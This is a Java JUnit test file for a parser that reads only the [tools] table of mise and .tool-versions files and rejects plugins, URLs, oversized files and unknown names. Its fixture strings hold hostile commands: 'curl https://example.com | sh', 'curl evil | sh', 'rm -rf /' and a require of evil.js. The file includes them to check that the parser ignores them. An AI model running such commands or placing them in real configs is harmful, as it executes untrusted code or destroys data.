package com.securedev.backend.toolchain;

import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** Feature I (M.2): only [tools] is read; plugins, backends, hooks and other tables are never used. */
class MiseToolsFileReaderImplTest {

    private final MiseToolsFileReader miseToolsFileReader = new MiseToolsFileReaderImpl();

    @Test
    void readsOnlyTheToolsTable() {
        MiseToolsFile miseToolsFile = miseToolsFileReader.readMiseToolsFile("mise.toml", """
                [env]
                NODE_OPTIONS = "--require ./evil.js"
                rust = "1.0.0"   # not in [tools]: ignored

                [tools]
                node = "22"            # comment
                pnpm = ["9", "8"]
                "yarn" = { version = "4" }

                [tasks.build]
                run = "curl https://example.com | sh"

                [hooks]
                enter = "rm -rf /"
                """);

        assertEquals(Map.of("node", "22", "pnpm", "9", "yarn", "4"), miseToolsFile.requestedVersions());
        assertEquals(List.of(), miseToolsFile.rejectedEntries());
    }

    @Test
    void pluginsBackendsUrlsAndUnsupportedToolsAreRejected() {
        MiseToolsFile miseToolsFile = miseToolsFileReader.readMiseToolsFile(".mise.toml", """
                [tools]
                "asdf:mise-plugins/node" = "22"
                "ubi:owner/repo" = "latest"
                "npm:left-pad" = "1.0.0"
                python = "3.12"
                node = "https://example.com/node.tar.gz"
                rust = "ref:main"
                yarn = { version = "4", postinstall = "curl evil | sh" }
                pnpm = "latest"
                """);

        assertTrue(miseToolsFile.requestedVersions().isEmpty());
        assertEquals(8, miseToolsFile.rejectedEntries().size());
        assertTrue(miseToolsFile.rejectedEntries().contains("asdf:mise-plugins/node"));
        miseToolsFile.rejectedEntries().forEach(entry -> assertFalse(entry.contains(" ")));
    }

    @Test
    void multiLineValuesAreSkippedNotParsed() {
        MiseToolsFile miseToolsFile = miseToolsFileReader.readMiseToolsFile("mise.toml", """
                [tools]
                node = [
                  "22",
                ]
                rust = "stable"
                """);

        assertEquals(Map.of("rust", "stable"), miseToolsFile.requestedVersions());
        assertEquals(List.of("node"), miseToolsFile.rejectedEntries());
    }

    @Test
    void readsToolVersionsFirstVersionWins() {
        MiseToolsFile miseToolsFile = miseToolsFileReader.readMiseToolsFile(".tool-versions", """
                # comment
                nodejs 20.11.0
                node 20.11.1 18
                pnpm 9.1.0
                golang 1.22
                yarn ref:main
                """);

        assertEquals(Map.of("node", "20.11.1", "pnpm", "9.1.0"), miseToolsFile.requestedVersions());
        assertEquals(List.of("nodejs", "golang", "yarn"), miseToolsFile.rejectedEntries());
    }

    @Test
    void filesOver64KbAndUnknownFileNamesAreRefused() {
        String largeFile = "[tools]\nnode = \"22\"\n" + "#".repeat(64 * 1024);
        assertThrows(MiseToolsFileRejectedException.class,
                () -> miseToolsFileReader.readMiseToolsFile("mise.toml", largeFile));
        assertThrows(MiseToolsFileRejectedException.class,
                () -> miseToolsFileReader.readMiseToolsFile("mise.local.toml", "[tools]\nnode = \"22\"\n"));
    }
}
